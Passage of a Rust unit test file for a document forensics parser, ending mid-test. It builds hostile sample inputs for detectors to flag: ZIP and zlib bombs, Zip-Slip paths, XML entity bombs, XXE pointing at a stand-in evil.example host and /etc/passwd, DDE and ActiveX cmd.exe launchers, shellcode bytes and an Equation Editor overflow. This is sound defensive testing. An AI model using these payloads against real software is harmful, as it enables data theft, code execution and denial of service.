//! Comprehensive unit tests (20 tests) for `parser::forensics_pro`.
//!
//! Covers:
//! - ZIP/Zlib/Deflate bomb ratio & streaming guard enforcement
//! - Zip-Slip path traversal & overlapping ZIP entry detection
//! - XML Billion-Laughs exponential/cyclic entities, XXE, external DTD, XInclude, deep nesting
//! - Embedded EPS/PostScript, SWF, JavaScript/ActiveX, DDE, OLE Equation CVE-2017-11882, shellcode
//! - Polyglot ZIP+PDF and HWP+PE/ELF trailing appended payload detection
//! - HWP5 record-header tag/size overflow, integer wraparound, level jump & control overrun attacks
//! - Truncated/corrupt HWP5 sector deflate carving & TLV record resynchronization (+ tables)
//! - Embedded PNG/JPEG/BMP image carving with CRC-32 validation
//! - EOCD-less HWPX ZIP Local File Header recovery (including bit-3 Data Descriptor mode)
//! - Truncated UTF-16LE & XML fragment repair
//! - HWP5 `FileHeader` 32-bit property + license flag decoding & read-only `ViewText` envelope inspection
//! - Privacy leak audit (author, history, path, printer, preview, email, IP, phone, checksum Korean RRN)
//! - Bit-exact KSSM Johab ↔ Unicode round-trip across ALL 11,172 modern Hangul syllables,
//!   Old Hangul Jamo (`U+1100..=U+11FF`), KS C 5601 symbols & Hanja, escape codes, and full engine pipeline.

use super::*;
use crate::model::{DocumentVersion, FileHeader};
use crate::parser::hwp5::crypto::encrypt_distribution_stream;
use crate::parser::hwp5::header::{FILE_HEADER_LEN, HWP5_SIGNATURE};
use crate::parser::hwp5::record::{pack_record_header, tags, write_record};
use flate2::Compression;
use flate2::write::{DeflateEncoder, ZlibEncoder};
use std::io::{Cursor, Write};

// ============================================================================
// Test Fixture Builders
// ============================================================================

fn build_file_header_bytes(
    ver: DocumentVersion,
    flags: u32,
    license_flags: u32,
    encrypt_version: u32,
    kogl_country: u8,
) -> [u8; FILE_HEADER_LEN] {
    let mut buf = [0u8; FILE_HEADER_LEN];
    buf[..HWP5_SIGNATURE.len()].copy_from_slice(HWP5_SIGNATURE);
    let ver_raw: u32 = ((ver.major as u32) << 24)
        | ((ver.minor as u32) << 16)
        | ((ver.build as u32) << 8)
        | (ver.revision as u32);
    buf[32..36].copy_from_slice(&ver_raw.to_le_bytes());
    buf[36..40].copy_from_slice(&flags.to_le_bytes());
    buf[40..44].copy_from_slice(&license_flags.to_le_bytes());
    buf[44..48].copy_from_slice(&encrypt_version.to_le_bytes());
    buf[48] = kogl_country;
    buf
}

fn deflate_raw(data: &[u8]) -> Vec<u8> {
    let mut enc = DeflateEncoder::new(Vec::new(), Compression::best());
    enc.write_all(data).expect("deflate write");
    enc.finish().expect("deflate finish")
}

fn zlib_compress(data: &[u8]) -> Vec<u8> {
    let mut enc = ZlibEncoder::new(Vec::new(), Compression::best());
    enc.write_all(data).expect("zlib write");
    enc.finish().expect("zlib finish")
}

fn utf16le_bytes(s: &str) -> Vec<u8> {
    let mut out = Vec::with_capacity(s.len() * 2);
    for u in s.encode_utf16() {
        out.extend_from_slice(&u.to_le_bytes());
    }
    out
}

fn build_hwp5_para_records(out: &mut Vec<u8>, level: u16, text: &str) {
    let mut para_text = utf16le_bytes(text);
    para_text.extend_from_slice(&0x000Du16.to_le_bytes());
    let nchars = (para_text.len() / 2) as u32;
    let mut hdr = vec![0u8; 22];
    hdr[0..4].copy_from_slice(&nchars.to_le_bytes());
    write_record(out, tags::PARA_HEADER, level, &hdr);
    write_record(out, tags::PARA_TEXT, level + 1, &para_text);
}

fn build_minimal_zip(entries: &[(&str, &[u8], bool)]) -> Vec<u8> {
    let mut out = Vec::new();
    let mut cd = Vec::new();

    for &(name, content, compress) in entries {
        let lfh_off = out.len() as u32;
        let crc = crc32_ieee(content);
        let (method, payload): (u16, Vec<u8>) = if compress {
            (8, deflate_raw(content))
        } else {
            (0, content.to_vec())
        };
        let comp_sz = payload.len() as u32;
        let uncomp_sz = content.len() as u32;
        let name_b = name.as_bytes();

        // Local File Header
        out.extend_from_slice(&ZIP_LFH_MAGIC);
        out.extend_from_slice(&20u16.to_le_bytes()); // version needed
        out.extend_from_slice(&0u16.to_le_bytes()); // flags
        out.extend_from_slice(&method.to_le_bytes());
        out.extend_from_slice(&0u16.to_le_bytes()); // mod time
        out.extend_from_slice(&0u16.to_le_bytes()); // mod date
        out.extend_from_slice(&crc.to_le_bytes());
        out.extend_from_slice(&comp_sz.to_le_bytes());
        out.extend_from_slice(&uncomp_sz.to_le_bytes());
        out.extend_from_slice(&(name_b.len() as u16).to_le_bytes());
        out.extend_from_slice(&0u16.to_le_bytes()); // extra len
        out.extend_from_slice(name_b);
        out.extend_from_slice(&payload);

        // Central Directory Header
        cd.extend_from_slice(&[0x50, 0x4B, 0x01, 0x02]);
        cd.extend_from_slice(&20u16.to_le_bytes()); // version made by
        cd.extend_from_slice(&20u16.to_le_bytes()); // version needed
        cd.extend_from_slice(&0u16.to_le_bytes()); // flags
        cd.extend_from_slice(&method.to_le_bytes());
        cd.extend_from_slice(&0u16.to_le_bytes());
        cd.extend_from_slice(&0u16.to_le_bytes());
        cd.extend_from_slice(&crc.to_le_bytes());
        cd.extend_from_slice(&comp_sz.to_le_bytes());
        cd.extend_from_slice(&uncomp_sz.to_le_bytes());
        cd.extend_from_slice(&(name_b.len() as u16).to_le_bytes());
        cd.extend_from_slice(&0u16.to_le_bytes()); // extra
        cd.extend_from_slice(&0u16.to_le_bytes()); // comment
        cd.extend_from_slice(&0u16.to_le_bytes()); // disk
        cd.extend_from_slice(&0u16.to_le_bytes()); // int attr
        cd.extend_from_slice(&0u32.to_le_bytes()); // ext attr
        cd.extend_from_slice(&lfh_off.to_le_bytes());
        cd.extend_from_slice(name_b);
    }

    let cd_off = out.len() as u32;
    let cd_size = cd.len() as u32;
    out.extend_from_slice(&cd);

    // End of Central Directory (EOCD)
    out.extend_from_slice(&ZIP_EOCD_MAGIC);
    out.extend_from_slice(&0u16.to_le_bytes());
    out.extend_from_slice(&0u16.to_le_bytes());
    out.extend_from_slice(&(entries.len() as u16).to_le_bytes());
    out.extend_from_slice(&(entries.len() as u16).to_le_bytes());
    out.extend_from_slice(&cd_size.to_le_bytes());
    out.extend_from_slice(&cd_off.to_le_bytes());
    out.extend_from_slice(&0u16.to_le_bytes());
    out
}

fn build_synthetic_pe_header() -> Vec<u8> {
    let mut pe = vec![0u8; 128];
    pe[0] = b'M';
    pe[1] = b'Z';
    pe[60..64].copy_from_slice(&0x40u32.to_le_bytes());
    pe[0x40..0x44].copy_from_slice(b"PE\0\0");
    pe
}

fn build_ole_summary_props(author: &str, last_saved_by: &str, comments: &str) -> Vec<u8> {
    fn vt_lpwstr(s: &str) -> Vec<u8> {
        let mut u = utf16le_bytes(s);
        u.extend_from_slice(&0u16.to_le_bytes());
        let mut p = Vec::new();
        p.extend_from_slice(&((u.len() / 2) as u32).to_le_bytes());
        p.extend_from_slice(&u);
        p
    }
    let props: Vec<(u32, u32, Vec<u8>)> = vec![
        (1, 2, 65001u16.to_le_bytes().to_vec()),
        (4, 31, vt_lpwstr(author)),
        (6, 31, vt_lpwstr(comments)),
        (8, 31, vt_lpwstr(last_saved_by)),
    ];
    let mut out = vec![0u8; 48];
    out[0..2].copy_from_slice(&0xFFFEu16.to_le_bytes());
    out[24..28].copy_from_slice(&1u32.to_le_bytes());
    out[44..48].copy_from_slice(&48u32.to_le_bytes());

    let hdr_sz = 8 + props.len() * 8;
    let mut sec = vec![0u8; hdr_sz];
    sec[4..8].copy_from_slice(&(props.len() as u32).to_le_bytes());
    for (i, (pid, vt, payload)) in props.iter().enumerate() {
        let rel = sec.len() as u32;
        let off = 8 + i * 8;
        sec[off..off + 4].copy_from_slice(&pid.to_le_bytes());
        sec[off + 4..off + 8].copy_from_slice(&rel.to_le_bytes());
        sec.extend_from_slice(&vt.to_le_bytes());
        sec.extend_from_slice(payload);
        while !sec.len().is_multiple_of(4) {
            sec.push(0);
        }
    }
    let sec_len = sec.len() as u32;
    sec[0..4].copy_from_slice(&sec_len.to_le_bytes());
    out.extend_from_slice(&sec);
    out
}

// ============================================================================
// 20 Thorough Unit Tests
// ============================================================================

#[test]
fn test_01_zip_bomb_ratio_and_streaming_guard() {
    // 1 MiB of zeros compresses to ~1 KiB (ratio ~1000x >> 100x limit)
    let zeros = vec![0u8; 1024 * 1024];
    let deflated = deflate_raw(&zeros);
    assert!(deflated.len() < 4096);

    let cfg = ForensicsConfig::default();
    let outcome = bounded_inflate_deflate(&deflated, "bomb.bin", &cfg);
    assert!(
        outcome.is_bomb(),
        "expected streaming bomb guard to trigger"
    );
    assert!(outcome.stats().aborted_early);
    assert!(outcome.stats().peak_ratio > cfg.max_inflate_ratio);

    let zip_bytes = build_minimal_zip(&[
        ("mimetype", b"application/hwp+zip", false),
        ("Contents/section0.xml", &zeros, true),
    ]);
    let (zip_rep, _xmls, _hits, findings) = scan_zip_security(&zip_bytes, &cfg);
    assert_eq!(zip_rep.bomb_entry_count, 1);
    assert!(
        findings
            .iter()
            .any(|f| f.category == FindingCategory::CompressionBomb
                && f.severity == RiskSeverity::Critical)
    );
}

#[test]
fn test_02_zlib_and_deflate_bomb_detection_in_hwp5() {
    let zeros = vec![0x41u8; 2 * 1024 * 1024];
    let z_bomb = zlib_compress(&zeros);
    let cfg = ForensicsConfig::default();
    let z_out = bounded_inflate_zlib(&z_bomb, "zlib_bomb", &cfg);
    assert!(z_out.is_bomb());

    // Build an HWP 5.0 CFB with a compressed BodyText/Section0 deflate bomb
    let mut comp = cfb::CompoundFile::create(Cursor::new(Vec::new())).expect("create cfb");
    let fh = build_file_header_bytes(
        DocumentVersion::default(),
        FileHeader::FLAG_COMPRESSED,
        0,
        0,
        0,
    );
    comp.create_stream("/FileHeader")
        .unwrap()
        .write_all(&fh)
        .unwrap();
    comp.create_storage("/BodyText").unwrap();
    comp.create_stream("/BodyText/Section0")
        .unwrap()
        .write_all(&deflate_raw(&zeros))
        .unwrap();
    let hwp5_bytes = comp.into_inner().into_inner();

    let sec = analyze_security(&hwp5_bytes, &cfg);
    assert!(sec.compression_bombs.bombs_detected >= 1);
    assert!(sec.findings.iter().any(|f| f.id == "FOR-ZLIB-001"));
}

#[test]
fn test_03_zip_slip_and_overlapping_entries_detection() {
    // Entry 1: Zip-Slip traversal; Entries 2 & 3: duplicate CD offset creating overlapping payloads
    let mut zip = build_minimal_zip(&[
        ("../../etc/passwd", b"root:x:0:0", false),
        ("Contents/a.xml", b"<a/>", false),
        ("Contents/b.xml", b"<b/>", false),
    ]);

    // Patch Central Directory entry #3's relative LFH offset to match entry #2 (overlapping payload!)
    let eocd = super::polyglot_security::find_zip_eocd_offset(&zip).expect("eocd");
    let cd_off = u32::from_le_bytes([
        zip[eocd + 16],
        zip[eocd + 17],
        zip[eocd + 18],
        zip[eocd + 19],
    ]) as usize;
    // Walk CD entries to find entry #2 and #3 LFH offset fields
    let mut pos = cd_off;
    let mut cd_positions = Vec::new();
    for _ in 0..3 {
        cd_positions.push(pos);
        let nlen = u16::from_le_bytes([zip[pos + 28], zip[pos + 29]]) as usize;
        let elen = u16::from_le_bytes([zip[pos + 30], zip[pos + 31]]) as usize;
        let clen = u16::from_le_bytes([zip[pos + 32], zip[pos + 33]]) as usize;
        pos += 46 + nlen + elen + clen;
    }
    let lfh2 = [
        zip[cd_positions[1] + 42],
        zip[cd_positions[1] + 43],
        zip[cd_positions[1] + 44],
        zip[cd_positions[1] + 45],
    ];
    zip[cd_positions[2] + 42..cd_positions[2] + 46].copy_from_slice(&lfh2);

    let cfg = ForensicsConfig::default();
    let (rep, _, _, findings) = scan_zip_security(&zip, &cfg);
    assert_eq!(rep.zip_slip_count, 1);
    assert!(rep.overlapping_entry_pairs >= 1);
    assert!(findings.iter().any(|f| f.id == "FOR-ZIP-003"));
    assert!(findings.iter().any(|f| f.id == "FOR-ZIP-007"));
}

#[test]
fn test_04_xml_billion_laughs_exponential_entity_detection() {
    let billion_laughs = br#"<?xml version="1.0"?>
<!DOCTYPE HWPML [
  <!ENTITY lol "lol">
  <!ENTITY lol1 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">
  <!ENTITY lol2 "&lol1;&lol1;&lol1;&lol1;&lol1;&lol1;&lol1;&lol1;&lol1;&lol1;">
  <!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;">
  <!ENTITY lol4 "&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;">
  <!ENTITY lol5 "&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;">
  <!ENTITY lol6 "&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;">
]>
<HWPML><BODY><P>&lol6;</P></BODY></HWPML>"#;

    let cfg = ForensicsConfig::default();
    let rep = analyze_xml_security(billion_laughs, "bomb.hml", &cfg);
    assert!(rep.entity_stats.has_doctype);
    assert_eq!(rep.entity_stats.entity_declaration_count, 7);
    assert!(rep.entity_stats.max_entity_chain_depth >= 6);
    assert!(rep.entity_stats.estimated_expanded_bytes >= 3_000_000);
    assert!(
        rep.findings
            .iter()
            .any(|f| f.id == "FOR-XML-001" && f.severity == RiskSeverity::Critical)
    );

    // Cyclic recursive entity test
    let cyclic = br#"<!DOCTYPE x [ <!ENTITY a "&b;"> <!ENTITY b "&a;"> ]><x>&a;</x>"#;
    let cyc_rep = analyze_xml_security(cyclic, "cyclic.xml", &cfg);
    assert!(cyc_rep.entity_stats.has_entity_cycle);
    assert!(cyc_rep.findings.iter().any(|f| f.id == "FOR-XML-001"));
}

#[test]
fn test_05_xml_xxe_external_dtd_and_xinclude_detection() {
    let mut xml = String::from(
        r#"<?xml version="1.0"?>
<?xml-stylesheet type="text/xsl" href="http://evil.example/a.xsl"?>
<!DOCTYPE HWPML SYSTEM "http://evil.example/evil.dtd" [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<HWPML xmlns:xi="http://www.w3.org/2001/XInclude">
  <xi:include href="file:///etc/shadow" parse="text"/>
  <BODY>&xxe;</BODY>"#,
    );
    // Add deep element nesting > 128
    for _ in 0..140 {
        xml.push_str("<n>");
    }
    for _ in 0..140 {
        xml.push_str("</n>");
    }
    xml.push_str("</HWPML>");

    let cfg = ForensicsConfig::default();
    let rep = analyze_xml_security(xml.as_bytes(), "xxe.hml", &cfg);
    assert!(rep.entity_stats.has_external_dtd);
    assert_eq!(rep.entity_stats.external_entity_count, 1);
    assert!(rep.has_xinclude);
    assert!(rep.has_xslt_or_stylesheet);
    assert!(rep.max_element_depth > cfg.max_xml_depth);
    assert!(rep.findings.iter().any(|f| f.id == "FOR-XML-002"));
    assert!(rep.findings.iter().any(|f| f.id == "FOR-XML-003"));
    assert!(rep.findings.iter().any(|f| f.id == "FOR-XML-004"));
    assert!(rep.findings.iter().any(|f| f.id == "FOR-XML-005"));
    assert!(rep.findings.iter().any(|f| f.id == "FOR-XML-006"));
}

#[test]
fn test_06_embedded_eps_swf_and_javascript_exploit_detection() {
    let eps = b"%!PS-Adobe-3.0 EPSF-3.0\ncurrentfile eexec\n(cmd) (%pipe%calc) cvx exec\n";
    let eps_hits = scan_embedded_exploits(eps, "/BinData/BIN0001.eps");
    assert!(
        eps_hits
            .iter()
            .any(|h| h.kind == ExploitKind::EpsPostScript && h.severity == RiskSeverity::Critical)
    );

    let mut swf = Vec::from(&b"CWS\x12"[..]);
    swf.extend_from_slice(&4096u32.to_le_bytes());
    let swf_hits = scan_embedded_exploits(&swf, "/BinData/BIN0002.swf");
    assert!(swf_hits.iter().any(|h| h.kind == ExploitKind::SwfFlash));

    let js_u16 = utf16le_bytes("var s = new ActiveXObject('WScript.Shell'); s.Run('cmd.exe');");
    let js_hits = scan_embedded_exploits(&js_u16, "/Scripts/DefaultJScript");
    assert!(
        js_hits
            .iter()
            .any(|h| h.kind == ExploitKind::VbScriptOrActiveX)
    );

    let mut sc = vec![0x90u8; 32];
    sc.extend_from_slice(&[0x64, 0xA1, 0x30, 0x00, 0x00, 0x00]); // mov eax, fs:[0x30]
    let sc_hits = scan_embedded_exploits(&sc, "/BinData/shellcode.bin");
    assert!(sc_hits.iter().any(
        |h| h.kind == ExploitKind::ShellcodeOrHeapSpray && h.severity == RiskSeverity::Critical
    ));
}

#[test]
fn test_07_ole_equation_editor_overflow_and_dde_detection() {
    // Construct an Equation Native stream with EQNOLEFILEHDR (28 bytes) + MTEF v3 + 48-byte FONT_DEF overflow
    let mut eq = Vec::new();
    eq.extend_from_slice(b"Equation Native\0");
    // 28-byte EQNOLEFILEHDR starting with 0x1C 0x00
    let mut hdr = [0u8; 28];
    hdr[0] = 0x1C;
    hdr[1] = 0x00;
    eq.extend_from_slice(&hdr);
    // 5-byte MTEF v3 header (version=3)
    eq.extend_from_slice(&[0x03, 0x01, 0x01, 0x03, 0x0A]);
    // FONT_DEF (0x08), typeface, style, + 48 'A' bytes overflowing 40-byte stack buffer
    eq.push(0x08);
    eq.push(0x01);
    eq.push(0x00);
    eq.extend_from_slice(&[b'A'; 48]);
    eq.push(0x00);

    let hits = scan_embedded_exploits(&eq, "/BinData/Equation Native");
    assert!(hits.iter().any(
        |h| h.kind == ExploitKind::OleEquationOverflow && h.severity == RiskSeverity::Critical
    ));

    let dde = b"DDEAUTO c:\\windows\\system32\\cmd.exe \"/k calc\"";
    let dde_hits = scan_embedded_exploits(dde, "Contents/section0.xml");
    assert!(dde_hits.iter().any(
        |h| h.kind == ExploitKind::DdeCommandInjection && h.severity == RiskSeverity::Critical
    ));

    let ole_drop = b"\x02\x00Ole10Native\x00payload_dropper.exe\x00";
    let ole_hits = scan_embedded_exploits(ole_drop, "/BinData/BIN0003.ole");
    assert!(
        ole_hits
            .iter()
            .any(|h| h.kind == ExploitKind::OleEmbeddedExecutable)
    );
}

#[test]
fn test_08_polyglot_zip_pdf_and_hwp_pe_elf_trailer_detection() {
    let cfg = ForensicsConfig::default();

    // 1. ZIP + PDF polyglot
    let mut pdf_zip =
        b"%PDF-1.7\n1 0 obj << /OpenAction << /S /JS /JS (alert(1)) >> >> endobj\n%%EOF\n".to_vec();
    let embedded_zip = build_minimal_zip(&[("payload.txt", b"hidden inside pdf", false)]);
    pdf_zip.extend_from_slice(&embedded_zip);

    let kind = ParserForensicsEngine::detect_container_kind(&pdf_zip);
    assert!(kind.is_polyglot());
    let poly = detect_polyglot_and_trailers(&pdf_zip, &cfg);
    assert!(poly.trailing_bytes >= embedded_zip.len());
    assert!(poly.findings.iter().any(|f| f.id == "FOR-POLY-002"));
    assert!(poly.findings.iter().any(|f| f.id == "FOR-POLY-003"));

    // 2. HWP 5.0 CFB + appended PE/MZ executable trailer
    let mut comp = cfb::CompoundFile::create(Cursor::new(Vec::new())).unwrap();
    let fh = build_file_header_bytes(DocumentVersion::default(), 0, 0, 0, 0);
    comp.create_stream("/FileHeader")
        .unwrap()
        .write_all(&fh)
        .unwrap();
    let mut hwp_pe = comp.into_inner().into_inner();
    hwp_pe.extend_from_slice(&build_synthetic_pe_header());

    let pe_poly = detect_polyglot_and_trailers(&hwp_pe, &cfg);
    assert!(pe_poly.trailing_bytes >= 128);
    assert!(
        pe_poly
            .payload_regions
            .iter()
            .any(|r| r.detected_signatures.contains(&"PE/MZ".to_string()))
    );
    assert!(
        pe_poly
            .findings
            .iter()
            .any(|f| f.severity == RiskSeverity::Critical)
    );

    // 3. HWP 5.0 CFB + appended ELF executable trailer
    let mut comp2 = cfb::CompoundFile::create(Cursor::new(Vec::new())).unwrap();
    comp2
        .create_stream("/FileHeader")
        .unwrap()
        .write_all(&fh)
        .unwrap();
    let mut hwp_elf = comp2.into_inner().into_inner();
    hwp_elf.extend_from_slice(b"\x7FELF\x02\x01\x01\x00\x00\x00\x00\x00\x00\x00\x00\x00");
    let elf_poly = detect_polyglot_and_trailers(&hwp_elf, &cfg);
    assert!(
        elf_poly
            .payload_regions
            .iter()
            .any(|r| r.detected_signatures.contains(&"ELF".to_string()))
    );
}

#[test]
fn test_09_hwp5_record_header_tag_and_size_overflow_attacks() {
    let cfg = ForensicsConfig::default();

    // Attack A: Extended 0xFFF size with 0xFFFF_FFFF integer wraparound
    let mut wrap_stream = Vec::new();
    let hdr_wrap = pack_record_header(tags::PARA_TEXT, 0, 0xFFF);
    wrap_stream.extend_from_slice(&hdr_wrap.to_le_bytes());
    wrap_stream.extend_from_slice(&0xFFFF_FFFFu32.to_le_bytes());
    let (aud_a, find_a) = audit_hwp5_record_stream(&wrap_stream, "/BodyText/Section0", &cfg);
    assert!(
        aud_a
            .anomalies
            .iter()
            .any(|a| a.kind == RecordAnomalyKind::IntegerWraparound)
    );
    assert!(find_a.iter().any(|f| f.severity == RiskSeverity::Critical));

    // Attack B: Invalid tag_id (3 < 16), level jump (0 -> 5), and PARA_TEXT 16-byte control overrun
    let mut bad_stream = Vec::new();
    write_record(&mut bad_stream, 3, 0, &[1, 2, 3, 4]); // InvalidTagId
    // PARA_TEXT at level 5 (LevelJumpExplosion) with dangling control code 0x000B at end (only 2 units instead of 8!)
    let mut bad_text = utf16le_bytes("Hi");
    bad_text.extend_from_slice(&0x000Bu16.to_le_bytes());
    bad_text.extend_from_slice(&0x0000u16.to_le_bytes());
    write_record(&mut bad_stream, tags::PARA_TEXT, 5, &bad_text);

    let (aud_b, _) = audit_hwp5_record_stream(&bad_stream, "/BodyText/Section0", &cfg);
    assert!(
        aud_b
            .anomalies
            .iter()
            .any(|a| a.kind == RecordAnomalyKind::InvalidTagId)
    );
    assert!(
        aud_b
            .anomalies
            .iter()
            .any(|a| a.kind == RecordAnomalyKind::LevelJumpExplosion)
    );
    assert!(
        aud_b
            .anomalies
            .iter()
            .any(|a| a.kind == RecordAnomalyKind::ParaTextControlOverrun)
    );
}

#[test]
fn test_10_hwp5_sector_deflate_carving_from_corrupt_container() {
    // Build a valid HWP5 BodyText record stream, compress it, and bury it inside a destroyed CFB
    let mut section_tlv = Vec::new();
    build_hwp5_para_records(&mut section_tlv, 0, "손상된 한글 문서 복구 테스트");
    build_hwp5_para_records(&mut section_tlv, 0, "Second salvaged paragraph 2026");

    let compressed_raw = deflate_raw(&section_tlv);
    // Destroyed 512-byte CFB header (zeroed out!) + sector-aligned deflated BodyText at offset 512
    let mut damaged = vec![0x00u8; 512];
    damaged.extend_from_slice(&compressed_raw);
    // Pad and append a second non-aligned zlib-wrapped stream
    damaged.extend_from_slice(&[0xAAu8; 73]);
    let mut second_tlv = Vec::new();
    build_hwp5_para_records(&mut second_tlv, 0, "비정렬 Zlib 스트림 복구");
    damaged.extend_from_slice(&zlib_compress(&second_tlv));

    let cfg = ForensicsConfig::forensic_recovery();
    let streams = scan_deflate_streams(&damaged, &cfg);
    assert!(
        streams.len() >= 2,
        "expected >= 2 carved compressed streams, got {}",
        streams.len()
    );

    let carved = carve_damaged_document(&damaged, &cfg);
    let joined: String = carved
        .paragraphs
        .iter()
        .map(|p| p.text.as_str())
        .collect::<Vec<_>>()
        .join("\n");
    assert!(joined.contains("손상된 한글 문서 복구 테스트"));
    assert!(joined.contains("Second salvaged paragraph 2026"));
    assert!(joined.contains("비정렬 Zlib 스트림 복구"));
}

#[test]
fn test_11_hwp5_tlv_record_resynchronization_across_corruption() {
    let mut stream = Vec::new();
    build_hwp5_para_records(&mut stream, 0, "복구 이전 첫 번째 문단");

    // Inject 37 bytes of corrupt garbage mid-stream (bad tag 0x0001 + bogus huge size)
    let corrupt_hdr = pack_record_header(1, 31, 0xFFE);
    stream.extend_from_slice(&corrupt_hdr.to_le_bytes());
    stream.extend_from_slice(&[
        0xDE, 0xAD, 0xBE, 0xEF, 0xFF, 0x00, 0x55, 0xAA, 0x11, 0x22, 0x33,
    ]);
    stream.extend_from_slice(&[0xCCu8; 22]);

    // Valid paragraph 2 after corruption hole
    build_hwp5_para_records(&mut stream, 0, "손상 구간 이후 재동기화된 문단");

    // Valid 2x2 table after paragraph 2
    write_record(&mut stream, tags::CTRL_HEADER, 1, b" lbt\x00\x00\x00\x00");
    let mut tbl_data = vec![0u8; 16];
    tbl_data[4..6].copy_from_slice(&2u16.to_le_bytes()); // rows = 2
    tbl_data[6..8].copy_from_slice(&2u16.to_le_bytes()); // cols = 2
    write_record(&mut stream, tags::TABLE, 2, &tbl_data);
    for cell_txt in ["항목", "금액", "도서", "15000"] {
        write_record(&mut stream, tags::LIST_HEADER, 2, &[0u8; 16]);
        build_hwp5_para_records(&mut stream, 3, cell_txt);
    }

    let cfg = ForensicsConfig::default();
    let (recs, events, paras, tables) = resync_hwp5_records(&stream, 0, &cfg);
    assert!(
        !events.is_empty(),
        "expected TLV resync event across garbage"
    );
    assert!(recs.iter().any(|r| r.after_resync));
    assert_eq!(paras.len(), 2);
    assert_eq!(paras[0].text, "복구 이전 첫 번째 문단");
    assert_eq!(paras[1].text, "손상 구간 이후 재동기화된 문단");
    assert!(paras[1].after_resync);
    assert_eq!(tables.len(), 1);
    assert_eq!(tables[0].row_count, 2);
    assert_eq!(tables[0].col_count, 2);
    assert_eq!(tables[0].cells, vec!["항목", "금액", "도서", "15000"]);

    let report = CarveReport {
        paragraphs: paras,
        tables,
        ..CarveReport::default()
    };
    let doc = report.to_recovered_document();
    assert_eq!(doc.sections[0].paragraphs.len(), 3); // 2 paragraphs + 1 table paragraph
}

#[test]
fn test_12_carve_embedded_png_jpeg_bmp_images() {
    // 1. Valid minimal PNG (32x16 IHDR + valid CRC + IEND)
    let mut png = Vec::from(&b"\x89PNG\r\n\x1A\n"[..]);
    let mut ihdr = Vec::new();
    ihdr.extend_from_slice(b"IHDR");
    ihdr.extend_from_slice(&32u32.to_be_bytes());
    ihdr.extend_from_slice(&16u32.to_be_bytes());
    ihdr.extend_from_slice(&[8, 2, 0, 0, 0]);
    png.extend_from_slice(&13u32.to_be_bytes());
    png.extend_from_slice(&ihdr);
    png.extend_from_slice(&crc32_ieee(&ihdr).to_be_bytes());
    png.extend_from_slice(&0u32.to_be_bytes());
    png.extend_from_slice(b"IEND");
    png.extend_from_slice(&crc32_ieee(b"IEND").to_be_bytes());

    // 2. Minimal JPEG (SOI + SOF0 64x48 + SOS + EOI)
    let jpeg: Vec<u8> = vec![
        0xFF, 0xD8, 0xFF, 0xC0, 0x00, 0x0B, 0x08, 0x00, 0x30, 0x00, 0x40, 0x01, 0x01, 0x11, 0x00,
        0xFF, 0xDA, 0x00, 0x06, 0x01, 0x01, 0x00, 0x00, 0x12, 0x34, 0xFF, 0xD9,
    ];

    // 3. Minimal BMP (16x16, DIB header 40, file size 70)
    let mut bmp = vec![0u8; 70];
    bmp[0] = b'B';
    bmp[1] = b'M';
    bmp[2..6].copy_from_slice(&70u32.to_le_bytes());
    bmp[14..18].copy_from_slice(&40u32.to_le_bytes());
    bmp[18..22].copy_from_slice(&16i32.to_le_bytes());
    bmp[22..26].copy_from_slice(&16i32.to_le_bytes());

    let mut blob = vec![0x55u8; 31];
    blob.extend_from_slice(&png);
    blob.extend_from_slice(&[0x00u8; 19]);
    blob.extend_from_slice(&jpeg);
    blob.extend_from_slice(&[0x77u8; 11]);
    blob.extend_from_slice(&bmp);

    let carved = carve_embedded_images(&blob, 16);
    assert_eq!(carved.len(), 3);
    assert_eq!(carved[0].format, ImageFormat::Png);
    assert_eq!((carved[0].width, carved[0].height), (Some(32), Some(16)));
    assert_eq!(carved[0].crc_valid, Some(true));
    assert!(carved[0].complete);

    assert_eq!(carved[1].format, ImageFormat::Jpeg);
    assert_eq!((carved[1].width, carved[1].height), (Some(64), Some(48)));
    assert!(carved[1].complete);

    assert_eq!(carved[2].format, ImageFormat::Bmp);
    assert_eq!((carved[2].width, carved[2].height), (Some(16), Some(16)));
    assert!(carved[2].complete);
}

#[test]
fn test_13_eocd_less_hwpx_zip_local_header_recovery_and_data_descriptor() {
    // Build a broken HWPX ZIP WITHOUT any Central Directory or EOCD:
    // Entry 1: stored `mimetype`
    // Entry 2: deflated `Contents/section0.xml` with bit-3 Data Descriptor (comp_size = 0 in LFH!)
    let mut broken_zip = Vec::new();

    // Entry 1: stored mimetype
    let mime = b"application/hwp+zip";
    let mime_crc = crc32_ieee(mime);
    broken_zip.extend_from_slice(&ZIP_LFH_MAGIC);
    broken_zip.extend_from_slice(&20u16.to_le_bytes());
    broken_zip.extend_from_slice(&0u16.to_le_bytes());
    broken_zip.extend_from_slice(&0u16.to_le_bytes()); // stored
    broken_zip.extend_from_slice(&0u32.to_le_bytes());
    broken_zip.extend_from_slice(&mime_crc.to_le_bytes());
    broken_zip.extend_from_slice(&(mime.len() as u32).to_le_bytes());
    broken_zip.extend_from_slice(&(mime.len() as u32).to_le_bytes());
    broken_zip.extend_from_slice(&8u16.to_le_bytes()); // "mimetype".len()
    broken_zip.extend_from_slice(&0u16.to_le_bytes());
    broken_zip.extend_from_slice(b"mimetype");
    broken_zip.extend_from_slice(mime);

    // Entry 2: deflated section0.xml using Data Descriptor (bit 3 = 0x0008, sizes=0 in LFH)
    let sec_xml =
        r#"<hs:sec><hp:p><hp:run><hp:t>EOCD 없는 HWPX 복구 성공</hp:t></hp:run></hp:p></hs:sec>"#
            .as_bytes();
    let sec_crc = crc32_ieee(sec_xml);
    let sec_comp = deflate_raw(sec_xml);
    let sec_name = b"Contents/section0.xml";

    broken_zip.extend_from_slice(&ZIP_LFH_MAGIC);
    broken_zip.extend_from_slice(&20u16.to_le_bytes());
    broken_zip.extend_from_slice(&0x0008u16.to_le_bytes()); // bit 3: Data Descriptor!
    broken_zip.extend_from_slice(&8u16.to_le_bytes()); // deflate
    broken_zip.extend_from_slice(&0u32.to_le_bytes());
    broken_zip.extend_from_slice(&0u32.to_le_bytes()); // crc in DD
    broken_zip.extend_from_slice(&0u32.to_le_bytes()); // comp_size in DD
